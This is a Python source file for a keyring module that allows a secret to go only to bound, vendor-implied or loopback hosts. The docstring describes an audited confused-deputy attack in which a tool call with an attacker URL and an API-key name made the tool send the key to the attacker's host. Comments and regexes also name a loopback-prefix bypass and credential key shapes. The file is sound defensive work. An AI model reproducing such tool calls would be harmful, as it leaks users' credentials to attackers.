# SPDX-License-Identifier: Apache-2.0
# <!-- AGENT_HEADER
# role: code
# purpose: Where a secret may be SENT — destination binding for every sink that
#   takes a secret name AND a destination from its caller.
# index: SHAPE_HOSTS | host_of | covers | bound_hosts | bind / unbind |
#   allowed_hosts | check | hosts_in_command | seed_from_config
# AGENT_HEADER_END -->
"""Destination binding: a secret goes only to the hosts it belongs to.

THE HOLE THIS CLOSES (audit 2026-11-12). Secrets-by-name stopped values from
reaching a model, but a tool that takes a NAME *and* a destination from its
caller is a confused deputy: ``repo_add(url="https://attacker/x.git",
token_key="ANTHROPIC_API_KEY")`` made okuro put the Anthropic key into the
Basic-auth of a clone to the attacker's host. The caller never saw the value;
okuro sent it for them.

THE RULE. A secret may be sent to a host only when that host is

* bound to it explicitly (``okuro keys bind NAME HOST`` — an OWNER action;
  agent sessions are refused that command, see ``okuro.keyring.agent_deny``), or
* implied by the value's own vendor shape (``sk-ant-…`` belongs to
  anthropic.com, ``ghp_…`` to github.com …), or
* loopback (okuro's own services on this machine).

A host matches a binding when it IS the bound domain or a subdomain of it — the
same semantics as ``okuro.ai_models.source_http.HostAuth.covers``.

Bindings are names + hosts only (``key_scope.json`` next to the vault, 0600),
never a value. On first use the file is SEEDED from the destinations okuro was
already configured with (managed repos, corpora), so nothing that works today
breaks; from then on a new (secret, host) pair needs the owner.
"""

from __future__ import annotations

import json
import logging
import os
import re
import stat
from pathlib import Path
from typing import Any, Iterable, Optional
from urllib.parse import urlsplit

log = logging.getLogger(__name__)

SCOPE_FILENAME = "key_scope.json"

#: Vendor key shapes whose home is fixed. Anchored on the whole value. A shape
#: that several vendors share (a bare ``sk-``) is NOT here: it needs a binding.
SHAPE_HOSTS: tuple[tuple[re.Pattern, tuple[str, ...]], ...] = (
    (re.compile(r"^sk-ant-[A-Za-z0-9_-]{16,}$"), ("anthropic.com",)),
    (re.compile(r"^sk-proj-[A-Za-z0-9_-]{16,}$"), ("openai.com",)),
    (re.compile(r"^(?:ghp|gho|ghu|ghs)_[A-Za-z0-9]{30,}$|^github_pat_[A-Za-z0-9_]{50,}$"),
     ("github.com", "githubusercontent.com")),
    (re.compile(r"^glpat-[A-Za-z0-9_-]{16,}$"), ("gitlab.com",)),
    (re.compile(r"^(?:ATBB|ATATT)[A-Za-z0-9_=-]{20,}$"),
     ("bitbucket.org", "atlassian.net", "atlassian.com")),
    (re.compile(r"^hf_[A-Za-z0-9]{30,}$"), ("huggingface.co", "hf.co")),
    (re.compile(r"^xox[baprs]-[A-Za-z0-9-]{10,}$|^xapp-[A-Za-z0-9-]{20,}$"), ("slack.com",)),
    (re.compile(r"^figd_[A-Za-z0-9_-]{30,}$"), ("figma.com",)),
    (re.compile(r"^AIza[A-Za-z0-9_-]{30,}$"), ("googleapis.com",)),
    (re.compile(r"^npm_[A-Za-z0-9]{30,}$"), ("npmjs.org", "npmjs.com")),
    (re.compile(r"^ntn_[A-Za-z0-9]{40,}$"), ("notion.com", "notion.so")),
    (re.compile(r"^shp(?:at|ss|ca|pa)_[a-fA-F0-9]{32}$"), ("myshopify.com", "shopify.com")),
)



# ── hosts ────────────────────────────────────────────────────────────


def host_of(destination: str) -> str:
    """The host of a URL, an scp-style ``user@host:path`` or a bare host.
    Lowercase, no port, no trailing dot. ``""`` when there is none."""
    d = (destination or "").strip()
    if not d:
        return ""
    if "://" in d:
        h = urlsplit(d).hostname or ""
    elif re.match(r"^[^/\s@]+@[^/\s:]+:", d):  # git@host:owner/repo
        h = d.split("@", 1)[1].split(":", 1)[0]
    else:
        h = d.split("/", 1)[0].rsplit(":", 1)[0] if d.count(":") <= 1 else d
    return h.lower().strip("[]").rstrip(".")


def is_loopback(host: str) -> bool:
    """This computer, by okuro.net.loopback — plus ``0.0.0.0``, which a command
    run here reaches locally. The old ``startswith("127.")`` let a secret go to
    ``127.attacker.example`` (todo 0eb63cc4)."""
    from okuro.net.loopback import is_loopback as _one

    return (host or "").strip().strip("[]") == "0.0.0.0" or _one(host)


def covers(domains: Iterable[str], host: str) -> bool:
    """``host`` is one of ``domains`` or a subdomain of one."""
    h = (host or "").lower().rstrip(".")
    return bool(h) and any(h == d or h.endswith("." + d) for d in domains)


#: URLs and scp-style git remotes inside a command line.
_URL_RX = re.compile(r"\b[a-zA-Z][a-zA-Z0-9+.-]*://[^\s'\"`<>|;)]+")
_SCP_RX = re.compile(r"\b[A-Za-z0-9._-]+@([A-Za-z0-9.-]+\.[A-Za-z]{2,}):")


def hosts_in_command(command: Iterable[str] | str) -> set[str]:
    """Every host a command line names explicitly (URLs, git@host:)."""
    text = command if isinstance(command, str) else " ".join(command)
    found = {host_of(m.group(0)) for m in _URL_RX.finditer(text)}
    found |= {m.group(1).lower() for m in _SCP_RX.finditer(text)}
    return {h for h in found if h}


# ── bindings (names + hosts, never values) ───────────────────────────


def _scope_path(storage: Any) -> Optional[Path]:
    d = getattr(storage, "_dir", None)
    return Path(d) / SCOPE_FILENAME if d else None


#: Seed sources come in versions. A scope file records the version it was
#: seeded to; a newer okuro adds ONLY the sources introduced since — never
#: re-reads older ones (a refused repo_add can leave its row behind, and
#: re-reading managed_repos would then bind that attacker host).
SEED_VERSION = 2
_SEED_KEY = "__seed__"


def _load(storage: Any) -> tuple[dict[str, list[str]], int]:
    """(bindings, seed level). Seeds the sources newer than the file's level."""
    path = _scope_path(storage)
    if path is None:
        return dict(getattr(storage, "bindings", {}) or {}), SEED_VERSION
    if path.exists():
        try:
            raw = json.loads(path.read_text())
        except (OSError, ValueError):
            log.warning("keyring scope: %s unreadable — treating as no bindings", path)
            return {}, SEED_VERSION
        data = {str(k): [str(h) for h in v] for k, v in raw.items() if isinstance(v, list)}
        level = raw.get(_SEED_KEY) if isinstance(raw.get(_SEED_KEY), int) else 1  # pre-version files: v1
    else:
        data, level = {}, 0
    if level >= SEED_VERSION:
        return data, level
    try:
        extra = seed_from_config(since=level)
    except Exception as exc:  # noqa: BLE001
        # Never persist a seed we could not read: the file would claim the
        # sources were seeded and never retry them. Retried on next use.
        log.warning("keyring scope: seed failed (%s) — not written, retried on next use",
                    type(exc).__name__)
        return data, level
    for name, hosts in extra.items():
        data[name] = sorted(set(data.get(name, [])) | set(hosts))
    _write(storage, data, SEED_VERSION)
    if extra:
        log.info("keyring scope: seeded %d secret(s) (sources v%d..v%d)", len(extra), level + 1, SEED_VERSION)
    return data, SEED_VERSION


def _read(storage: Any) -> dict[str, list[str]]:
    """Bindings. A store without a vault directory (a test double) keeps them
    in memory as ``storage.bindings``; nothing touches a real file then."""
    return _load(storage)[0]


def _write(storage: Any, data: dict[str, list[str]], seed_level: int) -> None:
    path = _scope_path(storage)
    if path is None:
        storage.bindings = data
        return
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_suffix(".tmp")
    out: dict[str, Any] = {k: sorted(set(v)) for k, v in sorted(data.items())}
    out[_SEED_KEY] = seed_level
    tmp.write_text(json.dumps(out, indent=2))
    os.chmod(tmp, stat.S_IRUSR | stat.S_IWUSR)
    os.replace(tmp, path)


def bound_hosts(name: str, storage: Any) -> list[str]:
    return sorted(_read(storage).get(name, []))


def bind(name: str, host: str, storage: Any) -> list[str]:
    """Allow secret ``name`` to be sent to ``host`` (and its subdomains)."""
    h = host_of(host)
    if not h:
        raise ValueError(f"not a host: {host!r}")
    data, level = _load(storage)
    data[name] = sorted(set(data.get(name, [])) | {h})
    _write(storage, data, level)
    return data[name]


def unbind(name: str, host: Optional[str], storage: Any) -> list[str]:
    """Drop one host (or, with ``host=None``, every host) from ``name``."""
    data, level = _load(storage)
    if host is None:
        data.pop(name, None)
    else:
        h = host_of(host)
        left = [x for x in data.get(name, []) if x != h]
        if left:
            data[name] = left
        else:
            data.pop(name, None)
    _write(storage, data, level)
    return data.get(name, [])


def shape_hosts(value: str) -> tuple[str, ...]:
    v = (value or "").strip()
    for rx, hosts in SHAPE_HOSTS:
        if rx.match(v):
            return hosts
    return ()


def allowed_hosts(name: str, value: str, storage: Any) -> set[str]:
    return set(bound_hosts(name, storage)) | set(shape_hosts(value))


def check(name: str, value: str, destination: str, storage: Any) -> None:
    """Raise :class:`okuro.keyring.refs.SecretRefError` (NAME only) unless
    ``value`` may be sent to ``destination``'s host."""
    from okuro.keyring.refs import SecretRefError

    host = host_of(destination)
    if not host:
        raise SecretRefError(name, "no destination host to check it against — refused")
    if is_loopback(host):
        return
    allowed = allowed_hosts(name, value, storage)
    if covers(allowed, host):
        return
    where = ", ".join(sorted(allowed)) or "no host yet"
    raise SecretRefError(
        name,
        f"may not be sent to {host} (allowed: {where}). If this is intended, the OWNER "
        f"runs: okuro keys bind {name} {host}",
    )


# ── first-use seed ───────────────────────────────────────────────────


def _seed_db_pairs(db: Any, query: str) -> list[tuple[str, str]]:
    rows = db.fetchall(query)
    return [((r["name"], r["dest"]) if isinstance(r, dict) else (r[0], r[1])) for r in rows]


def _seed_repos(db: Any) -> list[tuple[str, str]]:
    return _seed_db_pairs(db, "SELECT token_key AS name, url AS dest FROM managed_repos "
                              "WHERE token_key IS NOT NULL AND token_key != ''")


def _seed_corpora(db: Any) -> list[tuple[str, str]]:
    return _seed_db_pairs(db, "SELECT token_key AS name, source_ref AS dest FROM managed_corpora "
                              "WHERE token_key IS NOT NULL AND token_key != ''")


def _seed_briefing(db: Any) -> list[tuple[str, str]]:
    """The briefing mail password belongs to its mail host (smtp.<host>)."""
    rows = db.fetchall("SELECT key, value FROM briefing_settings "
                       "WHERE key IN ('password_key', 'mail_host')")
    kv = {(r["key"] if isinstance(r, dict) else r[0]): (r["value"] if isinstance(r, dict) else r[1])
          for r in rows}
    name, host = kv.get("password_key"), kv.get("mail_host")
    return [(name, host)] if name and host else []


def _seed_external_servers(_db: Any) -> list[tuple[str, str]]:
    """External MCP servers: each ``secret:<name>`` header belongs to its server."""
    from okuro.keyring.refs import parse_ref
    from okuro.mcp import external_servers as es

    section = es._section(es._read_config()) or {}
    servers = section.get("servers") or {}
    items = servers.items() if isinstance(servers, dict) else (
        (s.get("name"), s) for s in servers if isinstance(s, dict))
    out = []
    for _name, spec in items:
        if not isinstance(spec, dict) or not spec.get("url"):
            continue
        for value in (spec.get("headers") or {}).values():
            ref = parse_ref(value)
            if ref:
                out.append((ref, spec["url"]))
    return out


#: (version, source). A source runs when the scope file is older than it.
_SEED_SOURCES = (
    (1, _seed_repos),
    (1, _seed_corpora),
    (2, _seed_briefing),
    (2, _seed_external_servers),
)


def seed_from_config(since: int = 0) -> dict[str, list[str]]:
    """(secret, host) pairs okuro is already configured with, from the seed
    sources newer than ``since``. Raises when the DB is unreachable — the
    caller must then not record the seed as done."""
    from okuro.db import get_db

    db = get_db()
    pairs: dict[str, set[str]] = {}
    for version, source in _SEED_SOURCES:
        if version <= since:
            continue
        try:
            found = source(db)
        except Exception as exc:  # noqa: BLE001 — a table / config not there yet
            log.warning("keyring scope: seed source %s skipped (%s)", source.__name__, type(exc).__name__)
            continue
        for name, dest in found:
            h = host_of(dest or "")
            if name and h:
                pairs.setdefault(name, set()).add(h)
    return {k: sorted(v) for k, v in pairs.items()}


__all__ = [
    "SCOPE_FILENAME", "SEED_VERSION", "SHAPE_HOSTS", "host_of", "is_loopback", "covers", "hosts_in_command",
    "bound_hosts", "bind", "unbind", "shape_hosts", "allowed_hosts", "check", "seed_from_config",
]
